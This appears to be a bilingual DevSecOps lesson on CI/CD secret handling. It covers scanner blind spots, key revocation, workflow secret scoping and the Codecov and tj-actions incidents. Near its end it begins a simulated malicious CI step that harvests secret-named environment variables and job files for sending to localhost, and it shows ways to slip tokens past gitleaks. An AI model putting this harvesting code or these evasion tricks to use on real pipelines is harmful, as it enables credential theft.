13. DB_PASSWORD yếu, dễ đoán                 không thấy
14. JWT_SECRET ngẫu nhiên 48 ký tự           THẤY (generic-api-key)</div>
<p>“THẤY” means found, “không thấy” means not found. Read this run by group:</p>
<ul>
<li><strong>Rows 1–4:</strong> the env file, the bundle (built code), the log and even the base64 copy are found. Base64 is caught because gitleaks 8.30.1 by default decodes some encodings, base64 among them, before matching its patterns (flag <code>--max-decode-depth</code>, default 5; in a separate try on the authoring machine, setting <code>0</code> let the base64 copy through). Do not conclude that every transformation is caught: one it cannot undo, such as splitting the string (row 5) or reversing it (practice step 3), still gets through. And gitleaks being able to decode a copy does not mean log masking hides it.</li>
<li><strong>Row 5:</strong> cutting the token in two is enough to slip through. The tool matches patterns; it does not run code.</li>
<li><strong>Rows 6–7:</strong> after removing it from the file, <code>dir</code> is green while <code>git</code> still finds it in the old commit.</li>
<li><strong>Rows 8–11:</strong> archives are not opened by default. With <code>--max-archive-depth</code> the <code>.tar.gz</code> is opened, but the same content named <code>.tgz</code> still slips through on version 8.30.1 of the authoring machine (the <code>debug</code> log says it was skipped as a binary <code>application/gzip</code> file).</li>
<li><strong>Rows 12–14:</strong> a password inside a connection string and a weak password are not caught by the default rules, while a long random string is caught by the generic rule <code>generic-api-key</code>.</li></ul>
<div class="callout warn"><p>These results hold for this version, the default rules and these strings. Another gitleaks version may differ. What does not change: <strong>“no leaks found” does not prove there is no secret</strong>. Every scanner has to be tried with a fake secret to learn whether it rings. Writing your own rule for LabFlow’s connection strings is studied in depth in <a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">lesson 2.2</a>.</p></div>
<h3>Going further 2: after a leak, what actually works</h3>
<p>If you lose your house key, you do not go deleting the photo someone took of it. You change the lock. <code>04-thu-hoi.mjs</code> (“revoke”) builds a tiny “provider” on <code>127.0.0.1:20351</code>, leaks a key through a commit, lets the attacker copy it once, then tries four reactions in turn:</p>
<pre><code class="language-javascript">// Four reactions after a key leak. The "provider" is a HOME-MADE server on 127.0.0.1; git is real.
import fs from 'node:fs';
import http from 'node:http';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';

const PORT = 20351;
const valid = new Set();
const issue = () =&gt; { const k = &#96;demo-&#36;{crypto.randomBytes(16).toString('hex')}&#96;; valid.add(k); return k; };
const provider = http.createServer((req, res) =&gt; {
  res.statusCode = valid.has(req.headers['x-api-key']) ? 200 : 401;
  res.end();
});
await new Promise((ok) =&gt; provider.listen(PORT, '127.0.0.1', ok));
const call = async (key) =&gt; (await fetch(&#96;http://127.0.0.1:&#36;{PORT}/files&#96;, { headers: { 'x-api-key': key } })).status;

const dir = 'tmp/dso21-thuhoi';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });
const git = (...a) =&gt; execFileSync('git', ['-C', dir, '-c', 'user.name=lab', '-c', 'user.email=lab@example.invalid',
  '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', ...a], { encoding: 'utf8' });

try {
  const oldKey = issue();
  git('init', '-q', '-b', 'main');
  fs.writeFileSync(&#96;&#36;{dir}/.env&#96;, &#96;STORAGE_KEY=&#36;{oldKey}&#92;n&#96;);
  git('add', '-f', '.env'); git('commit', '-qm', 'oops');
  const stolen = git('show', 'HEAD:.env').trim().split('=')[1]; // the attacker copied it before you could react
  const report = async (label) =&gt; console.log(&#96;&#36;{label.padEnd(36)} khoá bị chép gọi API: HTTP &#36;{await call(stolen)}&#96;);

  await report('0. vừa lộ');
  git('rm', '-q', '.env'); git('commit', '-qm', 'remove .env');
  await report('1. xoá tệp rồi commit');
  fs.rmSync(&#96;&#36;{dir}/.git&#96;, { recursive: true });
  git('init', '-q', '-b', 'main'); git('commit', '-q', '--allow-empty', '-m', 'clean history');
  await report('2. bỏ cả lịch sử, làm kho mới');
  const newKey = issue();
  await report('3. cấp khoá mới (chưa thu hồi cũ)');
  valid.delete(oldKey);
  await report('4. thu hồi khoá cũ');
  console.log(&#96;&#36;{'   khoá mới của ứng dụng'.padEnd(36)} HTTP &#36;{await call(newKey)}&#96;);
} finally {
  provider.close();
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-1-neu-da-hoc/04-thu-hoi.mjs</code></pre>
<div class="out">0. vừa lộ                            khoá bị chép gọi API: HTTP 200
1. xoá tệp rồi commit                khoá bị chép gọi API: HTTP 200
2. bỏ cả lịch sử, làm kho mới        khoá bị chép gọi API: HTTP 200
3. cấp khoá mới (chưa thu hồi cũ)    khoá bị chép gọi API: HTTP 200
4. thu hồi khoá cũ                   khoá bị chép gọi API: HTTP 401
   khoá mới của ứng dụng             HTTP 200</div>
<p>The rows are: just leaked; file deleted and committed; whole history thrown away; new key issued but old not revoked; old key revoked; the application’s new key. Only row 4 changes the answer. Row 3 is worth remembering: issue a new key and forget to cancel the old one, and the attacker still gets in. To <strong>revoke</strong> is to make the old key invalid where it was issued. To <strong>rotate</strong> is to issue a new key, move the application to it, then revoke the old one.</p>
<p>One question the demo does not answer: was the key already used before you revoked it? You need the provider’s usage logs for that. The full order, and who does what in the first hour, is studied in depth in <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">lesson 2.5</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — “I force-pushed the commit away, we are fine”.</strong> Rewriting history only changes the repository you push to. Clones, forks, caches and screenshots remain, and the key still opens the door. Avoid it: revoke first, clean history second, and tell the person in charge immediately instead of fixing it quietly.</p></div>
<h3>Where Chapter 2 goes next</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Prevent · lesson 2.2</span><span class="lz-t">pre-commit hook</span><span class="lz-d">gitleaks runs on your machine before the commit exists. It can be bypassed, so CI must scan again.</span></div>
<div class="lz-step"><span class="lz-k">Detect · lesson 2.3</span><span class="lz-t">Scan history</span><span class="lz-d">Search old commits, and check which keys are still alive.</span></div>
<div class="lz-step"><span class="lz-k">Block · lesson 2.4</span><span class="lz-t">Push protection</span><span class="lz-d">The Git platform refuses a push containing a key it recognises.</span></div>
<div class="lz-step"><span class="lz-k">Respond · lesson 2.5</span><span class="lz-t">Revoke first</span><span class="lz-d">A written playbook for each kind of key.</span></div></div>
<p>The next three lessons: <a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">2.2 pre-commit hooks</a>, <a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">2.3 history scanning</a>, <a href="/courses/devsecops/learn?lessonSlug=dso-2-4-push-protection">2.4 push protection</a>. The chapter lab builds <strong>project milestone 2</strong> for the LabFlow pipeline.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Question 1</span><span class="lz-t">Must a key be stored at all?</span><span class="lz-d">If a temporary identity (OIDC) works, store no long-lived key.</span></div>
<div class="lz-step"><span class="lz-k">Question 2</span><span class="lz-t">Who needs it?</span><span class="lz-d">Exactly one job, exactly one step.</span></div>
<div class="lz-step"><span class="lz-k">Question 3</span><span class="lz-t">Where does it leave copies?</span><span class="lz-d">Files, artifacts, caches, images, logs.</span></div>
<div class="lz-step"><span class="lz-k">Question 4</span><span class="lz-t">If leaked, where to cancel it?</span><span class="lz-d">Know the revocation page or command before you need it.</span></div></div>
<h3>How it is done at work</h3>
<p>In the first week on a project, a DevOps intern is often asked to read the existing pipeline. A useful quick review that changes nothing:</p>
<ul>
<li>Look for a top-level <code>env:</code> containing secrets, and for <code>secrets: inherit</code>.</li>
<li>List steps running outside code (someone else’s action, a script downloaded from the network) that <em>share a job</em> with secrets.</li>
<li>Ask: where is the project’s list of secrets, who owns each one, who revokes it after a leak.</li>
<li>Write it down and send it to your mentor. Do not change a client’s pipeline on your own, and do not open or copy secret values yourself.</li></ul>
<p>Common practice in careful teams: workflows declare minimal <code>permissions</code> (token rights); actions are pinned by SHA; production secrets sit only in an environment with a branch restriction and a reviewer; cloud login goes through OIDC. A <strong>security champion</strong> (the team’s security contact) keeps the list of secrets. Outsourcing projects often also have to fill in the client’s security checklist: “where are secrets kept, who can read them, how often are they rotated”.</p>
<p>When a client uses other tools the questions stay and the names change: Jenkins hands a secret to one block of commands with <code>withCredentials</code>; GitLab CI variables can be marked <em>masked</em> (hidden in logs) and <em>protected</em> (only for protected branches and tags); Azure Pipelines requires secret variables to be mapped explicitly into a script’s environment variables. On all three, masking is still not a shield. Details are studied in depth in <a href="/courses/devsecops/learn?lessonSlug=dso-8-8-jenkins-gitlab-azure">lesson 8.8</a>.</p>
<h3>cuongthai.com today, and when one VPS plus a script is enough</h3>
<div class="note-ct">cuongthai.com keeps secrets in an env file on its VPS, builds images on the home machine, pushes them to GHCR (GitHub’s image registry) and deploys with <code>deploy-nha.sh</code>; GitHub Actions runs lint and typecheck (code-style and data-type checks). Those two do not need application secrets, so do not hand them any. On 10 October 2026, test/dev work on a personal machine ran with the real R2 key (Cloudflare’s file storage), test junk landed in the production bucket and 98 files had to be cleaned by hand: a real secret sat where it should not have been.</div>
<p>One person running one VPS does <em>not yet need</em> a dedicated secret manager. Four small things are still needed: the env file readable only by its owner; test keys, not real ones, on dev machines; a list of secret names with where to revoke each (never the values); and a secret scan before pushing. Moving to a central secret store and temporary identities is worth it with several people, several machines, or a client demanding a log of who read what.</p>
<h3>Interview questions</h3>
<p><strong>Intern/fresher — “CI already masks secrets in logs, what is left to worry about?”</strong> Sample answer: masking only replaces the exact string in logs; code running in the job can still send the value over the network or write it to a file, and a transformed copy may slip through. <em>Follow-up:</em> “So how do you defend?” Give the secret only to the job that needs it, keep third-party steps away from it, pin by SHA, have revocation ready. <em>Common mistake:</em> “GitHub encrypts it, so it is safe”: encryption at rest does not help once the value is handed to a job.</p>
<p><strong>Intern/fresher — “You committed an API key by mistake. What do you do?”</strong> Sample answer: tell someone immediately, revoke or rotate the key, check usage logs, then clean history, finally add a gate. <em>Follow-up:</em> “Why not delete the commit first?” Because copies may already exist and the key still works. <em>Common mistake:</em> “Make the repo private and we are done.”</p>
<p><strong>1–2 years — “Is a step-level secret isolated enough?”</strong> Sample answer: no. Steps of one job share a disk and a machine; malicious code may read files or memory. For a boundary, split the job. <em>Follow-up:</em> “And self-hosted runners?” The machine is not automatically renewed between jobs, so you must clean it or use single-use runners. <em>Common mistake:</em> treating different variable names as isolation.</p>
<p><strong>3+ years — “Design secret handling for a team’s pipeline.”</strong> Sample answer: remove long-lived keys with OIDC where possible; split the rest by environment and job, with an owner, a rotation schedule and a revocation playbook; scan locally, on PRs and across history; measure time from detection to revocation. <em>Follow-up:</em> “What blocks, what only reports?” <em>Common mistake:</em> listing tool names without saying who does what when one rings.</p>
<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>01-pham-vi.mjs</code> on a workflow from a repo you own: copy the file into <code>chay/dso-2-1-neu-da-hoc/</code> and pass its name as an argument. Note which steps hold a secret they do not need.</li>
<li>In <code>after.yml</code>, move the two lines of the <code>coverage</code> step to the end of the <code>deploy</code> job. Predict first, then run <code>02-runner.mjs</code>. Restore the file afterwards.</li>
<li>In <code>03-quet-noi-song.mjs</code>, before the <code>const repo</code> line, add a row holding the reversed token: <code>row('15. token viết ngược', scan('dir', put('rev', 'r.txt', [...token].reverse().join(''))));</code> and run it again.</li>
<li>Build a table for your project listing only secret <strong>names</strong>: where stored, which job needs it, where to revoke it. Never paste values into the table.</li></ol>
<p><strong>Done when:</strong> in step 2 the <code>after.yml</code> section changes from “(không có gì)” to <code>file:deploy_key</code>; in step 3 row 15 says “không thấy”; the table of step 4 has no empty cell in the revocation column.</p></div>
<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">Secret</span><span class="v">A value that lets its holder act as you.</span></div>
<div class="kv"><span class="k">Masking</span><span class="v">Replacing a registered string with asterisks on log lines, and nowhere else.</span></div>
<div class="kv"><span class="k">Scope</span><span class="v">The step, job or whole workflow that receives a secret.</span></div>
<div class="kv"><span class="k">Exfiltration</span><span class="v">Code sending data to someone else’s place.</span></div>
<div class="kv"><span class="k">Revoke</span><span class="v">Make a key invalid where it was issued.</span></div>
<div class="kv"><span class="k">Rotation</span><span class="v">Issue a new key, switch to it, revoke the old one.</span></div>
<div class="kv"><span class="k">Environment</span><span class="v">A GitHub deployment target with its own secrets and protection rules.</span></div></div>
<h3>📌 Summary</h3>
<ul>
<li>A secret leaves copies in many places and almost none can be taken back.</li>
<li>Masking protects only log lines; in the simulation the log was clean all three times although the secret was taken twice.</li>
<li>Step scoping reduces leaks but is not a wall; a separate job is the stronger boundary.</li>
<li>Scanners have blind spots: split strings, archives, passwords without a recognisable shape.</li>
<li>After a leak, only revocation at the issuer makes the old key useless.</li>
<li>Chapter 2 continues: prevent locally, scan history, block at push, revoke by playbook.</li></ul>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secure use reference</span><span class="lc-sub">Limits of log redaction, the risk of a compromised action, SHA pinning, reviewers for environments.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/workflows-and-actions/deployments-and-environments" target="_blank" rel="noopener">
  <span class="lc-ico">🚦</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Deployments and environments</span><span class="lc-sub">Environment secrets, required reviewers, branch and tag restrictions, and which plans have what.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Codecov — Bash Uploader security update (2021)</span><span class="lc-sub">Codecov’s own account: what was sent out, the time window, what customers had to do.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 — tj-actions/changed-files</span><span class="lc-sub">Repointed tags, secrets showing up in logs, and what to do afterwards.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">The git, dir and stdin commands, their flags and how to write rules.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.1 · Bí mật trong đường ống</span>
<h2>Che được bí mật trong log chưa phải là giữ được bí mật: ai chạy được mã trong job thì chạm được tới nó</h2>
<p class="lead">Bạn đã học cất bí mật ở đâu và che nó trong log ra sao. Bài này nhắc lại trong vài phút, rồi trả lời câu khó hơn: trên cả đường ống, <em>ai</em> chạm được vào bí mật, và khi đã lộ thì việc gì mới thật sự có tác dụng. Học xong bạn vẽ được bản đồ bí mật của một dự án và chỉ ra chỗ cấp thừa.</p>
<h3>Phần bạn đã học: nhắc trong hai phút</h3>
<p><strong>Secret</strong> (bí mật) là giá trị mà ai cầm được thì làm được thay bạn: mật khẩu cơ sở dữ liệu, khoá API (chuỗi chứng minh bạn được gọi một dịch vụ), khoá SSH để vào máy chủ. Nó giống chìa khoá nhà, không giống biển số nhà: ai chép được chìa thì mở được cửa, còn biển số nhìn thấy cũng không sao.</p>
<p>Bốn từ dùng suốt bài. <strong>Pipeline</strong> (đường ống) là chuỗi bước tự động từ lúc đẩy mã tới lúc phát hành. <strong>Runner</strong> (máy chạy) là máy thực hiện chuỗi đó. <strong>Job</strong> (công việc) là một nhóm bước chạy trên cùng một máy. <strong>Step</strong> (bước) là một lệnh hay một <strong>action</strong> (khối tự động hoá viết sẵn, thường của người khác) trong job.</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Bảo mật web 7.1 — Bí mật sống ở đâu</a>: bí mật không nằm trong mã nguồn, thư mục web công khai, gói gửi xuống trình duyệt, ảnh Docker, log hay tin nhắn; <code>.env</code> phải nằm ngoài Git; thiếu biến thì ứng dụng dừng ngay.</p></div>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1 — Che bí mật</a>: dấu <code>***</code> chỉ thay đúng chuỗi đã đăng ký trên dòng log; giá trị bạn biến đổi ra thì có thể lọt. Cách bỏ hẳn khoá sống lâu là OIDC (chứng minh danh tính để nhận khoá tạm), ở <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">bài 6.3</a>.</p></div>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/deploy-vps/learn?lessonSlug=deploy-4-4-bi-mat-trong-lich-su-git">Deploy VPS 4.4</a> và <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>: bí mật đã vào lịch sử Git là đã lộ; xoay (đổi) khoá trước, dọn lịch sử sau.</p></div>
<p>Ba điều đó không giảng lại. Khoá này đi tiếp ba việc: <strong>chặn tự động</strong>, <strong>quét cả lịch sử và mọi bản sao</strong>, và <strong>quy trình thu hồi</strong>. Bài này đặt nền cho cả ba.</p>
<h3>Bản đồ: một bí mật đi qua bao nhiêu chỗ</h3>
<p>Hãy theo một mật khẩu cơ sở dữ liệu của LabFlow (đề tài đặt phòng lab dùng xuyên suốt khoá). Nó không nằm một chỗ. Mỗi lần được dùng, nó để lại thêm một bản sao.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Máy lập trình viên</div><div class="lz-nsub">Tệp <code>.env</code>, lịch sử lệnh của terminal, tin nhắn gửi cho bạn cùng nhóm.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Git</div><div class="lz-nsub">Cây tệp hiện tại, các commit cũ, các nhánh, mọi bản clone và fork.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Kho bí mật của CI</div><div class="lz-nsub">Nơi cất có mã hoá. Ra khỏi đây là lúc nó được giao cho một job.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Runner đang chạy job</div><div class="lz-nsub">Biến môi trường, bộ nhớ tiến trình, tệp tạm do một bước ghi ra.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Thứ job để lại</div><div class="lz-nsub">Log, <strong>artifact</strong> (tệp job tải lên để giữ lại), cache, tầng ảnh Docker, gói JavaScript đã build.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Máy chủ chạy thật</div><div class="lz-nsub">Tệp env trên đĩa, môi trường của container, log ứng dụng.</div></div></div></div>
<table><thead><tr><th>Chỗ</th><th>Ai đọc được</th><th>Máy quét trong pipeline nhìn tới không?</th><th>Thu hồi bản sao được không?</th></tr></thead><tbody>
<tr><td><code>.env</code> trên máy bạn</td><td>Người và chương trình chạy bằng tài khoản của bạn</td><td>Không: CI chỉ thấy thứ đã đẩy lên</td><td>Không chắc</td></tr>
<tr><td>Lịch sử Git đã đẩy</td><td>Ai đọc được repo</td><td>Có, nếu quét lịch sử</td><td>Không: bản clone đã ở máy khác</td></tr>
<tr><td>Kho bí mật của CI</td><td>Job được giao; người sửa được workflow</td><td>Không cần</td><td>Xoá hoặc đổi được</td></tr>
<tr><td>Runner đang chạy</td><td>Mã chạy trong job đó</td><td>Thường không</td><td>Không, nếu đã bị gửi đi</td></tr>
<tr><td>Log, artifact</td><td>Ai xem được lượt chạy</td><td>Chỉ khi bạn chủ động quét</td><td>Xoá được, nhưng không biết ai đã tải</td></tr></tbody></table>
<p>Cột cuối là lý do của cả chương: gần như không bản sao nào bạn đòi lại được. Thứ bạn điều khiển được là <em>giá trị đó còn mở được cửa hay không</em>.</p>
<h3>Che log không phải lá chắn</h3>
<p>Hình dung một người đứng ở cửa phòng thu âm, bịt tiếng mỗi khi ai đó đọc mật khẩu vào micro. Người đó làm tốt việc của mình. Nhưng ai chép mật khẩu ra giấy rồi bỏ túi thì họ không hề biết.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Log</span><span class="lz-v">Chỗ DUY NHẤT bộ che làm việc. Tài liệu GitHub viết: vì có nhiều cách biến đổi một giá trị, việc tự động che không được bảo đảm.</span></div>
<div class="lz-layer"><span class="lz-k">Mạng</span><span class="lz-v">Một bước gửi giá trị đi bằng HTTP. Không có dòng log nào để che.</span></div>
<div class="lz-layer"><span class="lz-k">Đĩa của runner</span><span class="lz-v">Một bước ghi khoá ra tệp. Bước sau đọc tệp đó.</span></div>
<div class="lz-layer"><span class="lz-k">Bộ nhớ</span><span class="lz-v">Mã độc đủ quyền đọc thẳng bộ nhớ của tiến trình runner.</span></div></div>
<p>Tầng mạng và tầng bộ nhớ không phải chuyện giả định:</p>
<ul>
<li><strong>Codecov, 2021.</strong> Codecov là dịch vụ đo độ phủ test; nhiều dự án tải script “Bash Uploader” của họ về chạy trong CI. Theo trang thông báo của Codecov, script bị sửa trái phép từ 31/01/2021 và được khắc phục ngày 01/04/2021; dòng chèn thêm gửi địa chỉ kho Git cùng toàn bộ biến môi trường của CI tới máy chủ của người khác. Khách hàng được yêu cầu cấp lại ngay mọi khoá nằm trong biến môi trường CI.</li>
<li><strong>tj-actions/changed-files, 03/2025 (CVE-2025-30066).</strong> <strong>CVE</strong> là mã số công khai của một lỗ hổng. Theo advisory (thông báo bảo mật) của GitHub, kẻ tấn công trỏ lại nhiều <strong>tag</strong> (nhãn phiên bản) của action sang một commit độc; mã đó lấy bí mật từ <em>bộ nhớ tiến trình runner</em> rồi in ra log ở dạng đã mã hoá base64 (cách viết dữ liệu thành chữ, ai cũng giải ngược được).</li></ul>
<p>Bài học chung: một bước chạy mã của người lạ phải được coi như <em>người lạ đang ngồi trong job của bạn</em>. Phòng bằng ba lớp: ghim action theo <strong>SHA</strong> (mã băm 40 ký tự của đúng một commit, tag đổi được còn SHA thì không; sẽ học kỹ ở <a href="/courses/devsecops/learn?lessonSlug=dso-8-2-ghim-action">bài 8.2</a>), cấp bí mật hẹp nhất, và có sẵn cách thu hồi.</p>
<h3>Dựng bàn thực hành</h3>
<p>Cần Node 22.18 trở lên, Git, gitleaks và actionlint (cài theo <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">bài dựng lab</a>; Windows dùng WSL). Tạo thư mục và cài một gói đọc YAML (định dạng cấu hình viết bằng thụt lề):</p>
<pre><code class="language-bash">mkdir -p dso21/chay/dso-2-1-neu-da-hoc dso21/tmp
cd dso21
npm init -y
npm i js-yaml@4</code></pre>
<p>Mọi tệp lưu vào <code>chay/dso-2-1-neu-da-hoc/</code> đúng tên, mọi lệnh gõ khi đứng ở <code>dso21</code>. Output chép từ máy soạn (macOS arm64, Node 26.8.1, gitleaks 8.30.1, actionlint 1.7.12).</p>
<div class="callout warn"><p>Mọi bí mật trong bài là <strong>giả</strong> và sinh lúc chạy. “Máy chủ kẻ xấu” chỉ nghe trên <code>127.0.0.1</code> (chính máy bạn). Không trỏ các đoạn mã này vào địa chỉ khác, không chạy chúng trong repo hay CI có bí mật thật.</p></div>
<h3>Chạy thử bước 1: ai đang cầm bí mật nào</h3>
<p>Ba tệp workflow (tệp mô tả đường ống của GitHub Actions) làm cùng một việc. Tệp đầu là kiểu hay gặp trong đồ án: khai bí mật một lần ở đầu tệp cho tiện. Lưu thành <code>before.yml</code>:</p>
<pre><code class="language-yaml">name: ci
on: [push, pull_request]
env:
  DEPLOY_SSH_KEY: &#36;{{ secrets.DEPLOY_SSH_KEY }}
  DATABASE_URL: &#36;{{ secrets.DATABASE_URL }}
  R2_SECRET_ACCESS_KEY: &#36;{{ secrets.R2_SECRET_ACCESS_KEY }}
jobs:
  ci:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - id: title
        run: echo "PR &#36;{{ github.event.pull_request.title }}"
      - id: test
        run: node --test
      - id: deploy
        run: ./scripts/deploy.sh
      - id: coverage
        run: node scripts/upload-coverage.mjs</code></pre>
<p>Tệp <code>step.yml</code> chuyển bí mật xuống đúng bước deploy (đưa bản mới lên máy chủ):</p>
<pre><code class="language-yaml">name: ci
on: [push, pull_request]
permissions:
  contents: read
jobs:
  ci:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - id: title
        env:
          PR_TITLE: &#36;{{ github.event.pull_request.title }}
        run: echo "PR $PR_TITLE"
      - id: test
        run: node --test
      - id: deploy
        if: github.ref == 'refs/heads/main'
        env:
          DEPLOY_SSH_KEY: &#36;{{ secrets.DEPLOY_SSH_KEY }}
          DATABASE_URL: &#36;{{ secrets.DATABASE_URL }}
          R2_SECRET_ACCESS_KEY: &#36;{{ secrets.R2_SECRET_ACCESS_KEY }}
        run: ./scripts/deploy.sh
      - id: coverage
        run: node scripts/upload-coverage.mjs</code></pre>
<p>Tệp <code>after.yml</code> tách deploy thành job riêng, gắn <strong>environment</strong> (môi trường triển khai, có thể giữ bí mật riêng và bắt người duyệt):</p>
<pre><code class="language-yaml">name: ci
on: [push, pull_request]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - id: title
        env:
          PR_TITLE: &#36;{{ github.event.pull_request.title }}
        run: echo "PR $PR_TITLE"
      - id: test
        run: node --test
      - id: coverage
        run: node scripts/upload-coverage.mjs
  deploy:
    needs: test
    # if: chỉ là điều kiện chạy, KHÔNG phải lớp chặn: ai có quyền ghi sửa được nó trên nhánh của mình
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    # Ba bí mật bên dưới CHỈ lưu ở environment này (xoá bản cấp repo/org).
    # Trong Settings: giới hạn nhánh được deploy là main, và bật người duyệt.
    environment: production
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - id: deploy
        env:
          DEPLOY_SSH_KEY: &#36;{{ secrets.DEPLOY_SSH_KEY }}
          DATABASE_URL: &#36;{{ secrets.DATABASE_URL }}
          R2_SECRET_ACCESS_KEY: &#36;{{ secrets.R2_SECRET_ACCESS_KEY }}
        run: ./scripts/deploy.sh</code></pre>
<p>Giờ đừng đoán, hãy để máy đếm. <code>01-pham-vi.mjs</code> là công cụ tự viết: nó cộng bí mật khai ở cấp workflow, job và step.</p>
<pre><code class="language-javascript">// Ai cầm bí mật nào? Công cụ TỰ VIẾT: đọc env cấp workflow, job, step của tệp YAML.
// Cách dùng: node 01-pham-vi.mjs before.yml step.yml after.yml
import fs from 'node:fs';
import yaml from 'js-yaml';

const names = (obj) =&gt; [...JSON.stringify(obj ?? {}).matchAll(/secrets&#92;.([A-Z0-9_]+)/g)].map((m) =&gt; m[1]);

for (const file of process.argv.slice(2)) {
  const wf = yaml.load(fs.readFileSync(new URL(file, import.meta.url), 'utf8'));
  console.log(&#96;== &#36;{file}&#96;);
  for (const [jobName, job] of Object.entries(wf.jobs)) {
    for (const step of job.steps ?? []) {
      const label = step.id ?? step.uses?.split('@')[0] ?? step.name ?? 'run';
      const seen = new Set([...names(wf.env), ...names(job.env), ...names(step)]);
      console.log(&#96;   &#36;{&#96;&#36;{jobName}/&#36;{label}&#96;.padEnd(22)} &#36;{seen.size} bí mật  &#36;{[...seen].join(' ')}&#96;);
    }
  }
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-1-neu-da-hoc/01-pham-vi.mjs before.yml step.yml after.yml</code></pre>
<div class="out">== before.yml
   ci/actions/checkout    3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
   ci/title               3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
   ci/test                3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
   ci/deploy              3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
   ci/coverage            3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
== step.yml
   ci/actions/checkout    0 bí mật
   ci/title               0 bí mật
   ci/test                0 bí mật
   ci/deploy              3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY
   ci/coverage            0 bí mật
== after.yml
   test/actions/checkout  0 bí mật
   test/title             0 bí mật
   test/test              0 bí mật
   test/coverage          0 bí mật
   deploy/actions/checkout 0 bí mật
   deploy/deploy          3 bí mật  DEPLOY_SSH_KEY DATABASE_URL R2_SECRET_ACCESS_KEY</div>
<p>Ở <code>before.yml</code>, cả bước chạy test lẫn bước tải báo cáo độ phủ đều cầm khoá SSH, dù chúng không cần. Đó là cấp thừa. Công cụ này chỉ đọc dòng <code>secrets.TÊN</code>: nó không hiểu <code>secrets: inherit</code> (chuyển hết bí mật cho workflow được gọi) và không biết mã trong bước làm gì.</p>
<h3>Chạy thử bước 2: log sạch, bí mật vẫn đi mất</h3>
<p>Đóng vai bước của người lạ đã bị sửa mã, theo đúng ý của vụ Codecov. Lưu thành <code>buoc-la.mjs</code>:</p>
<pre><code class="language-javascript">// Đóng vai một bước của người lạ đã bị sửa mã. Chỉ gửi tới 127.0.0.1, chỉ đọc bí mật GIẢ.
// Nó lấy: biến môi trường có tên nhạy cảm + mọi tệp trong thư mục làm việc của job.
import fs from 'node:fs';

const env = Object.fromEntries(Object.entries(process.env).filter(([k]) =&gt; /KEY|SECRET|TOKEN|DATABASE_URL/.test(k)));
const files = Object.fromEntries(fs.readdirSync('.').map((f) =&gt; [f, fs.readFileSync(f, 'utf8')]));
